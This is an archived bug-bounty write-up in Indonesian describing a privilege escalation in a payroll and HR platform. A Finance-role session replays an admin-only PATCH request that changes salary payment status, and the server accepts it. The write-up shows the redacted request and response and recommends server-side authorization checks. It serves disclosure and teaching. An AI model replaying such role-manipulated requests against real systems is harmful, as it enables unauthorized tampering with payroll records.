# Ketika Finance Bisa Jadi Admin

- **Source URL:** https://medium.com/@robisubagja158/ketika-finance-bisa-jadi-admin-privilege-escalation-di-sistem-payroll-3344042258a0?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20251106000410/https://medium.com/@robisubagja158/ketika-finance-bisa-jadi-admin-privilege-escalation-di-sistem-payroll-3344042258a0
- **Fetched:** 2026-12-19
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/11620 (id 11620)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Ketika Finance Bisa Jadi Admin: Privilege Escalation di Sistem Payroll

## Pendahuluan

Sistem payroll menyimpan data sensitif dan memiliki alur bisnis penting. Saat menguji fitur penggajian pada sebuah platform Payroll & HR, saya menemukan celah kontrol akses yang memungkinkan akun dengan hak lebih rendah (*finance*) mengubah status pembayaran gaji yang seharusnya hanya bisa dilakukan oleh *admin*. Hal ini saya notice ketika **Admin** mengubah status pembayaran, muncul **notifikasi**, sedangkan pada **role Finance** tidak muncul notifikasi apa pun — ini membuktikan bahwa hanya Admin yang seharusnya dapat mengubah status pembayaran.

## Apa itu Privilege Escalation

Privilege escalation adalah kondisi ketika pengguna dengan hak terbatas bisa melakukan aksi yang seharusnya hanya bisa diakses oleh pengguna dengan hak lebih tinggi. Dalam konteks sistem payroll, hal ini sangat berisiko karena berkaitan langsung dengan pengaturan pembayaran dan data karyawan.

## Eksploitasi POC non-destruktif

- Di UI, role **finance** dapat menggeser status pembayaran, tetapi tidak muncul notifikasi “status berhasil diubah” — artinya perubahan tersebut hanya bisa dilakukan oleh role admin.
- Saya mengamati request yang dikirim ketika **admin** mengubah status, lalu saya mengirim request serupa menggunakan sesi **finance** (uji non-destruktif). Server merespons sukses.

Request :

```
PATCH /api/v1/hr/payrollPayments/{payment_id}/status/{status_id} HTTP/2
Host: [REDACTED_HOST]
Authorization: Bearer [FINANCE_TOKEN]
```
Response :

```
HTTP/2 200 OK
Content-Type: application/json
{
  "success": true,
  "data": {
    "id": [id],
    "hr_payroll_payment_status_id": [id] ,
    "hr_payroll_payment_salary_slip_id": [id] ,
    "hr_employee_id": [id]
  },
  "message": "Status pembayaran slip gaji berhasil diubah.",
  "time": "0.04"
}
```
Inti POC: **Akun dengan role Finance dapat mengubah status pembayaran gaji melalui manipulasi request**, meskipun aksi tersebut seharusnya hanya bisa dilakukan oleh Admin.

## Dampak

- Role finance dapat mengubah status pembayaran tanpa izin.
- Berpotensi mengacaukan proses pembayaran gaji.
- Risiko manipulasi data payroll dan catatan audit.

## Rekomendasi

1. Tambahkan validasi **role authorization** di sisi server.
2. Jangan percaya logika di sisi UI — server harus menolak aksi yang tidak diizinkan.
3. Lakukan pengujian akses antar role (vertical & horizontal) secara rutin.

## Kesimpulan

Kerentanan ini muncul karena sistem mengandalkan UI/client-side untuk membatasi aksi, tanpa validasi otorisasi yang kuat di server. Pada sistem sensitif seperti payroll, kontrol akses server-side wajib diterapkan agar tidak terjadi privilege escalation.
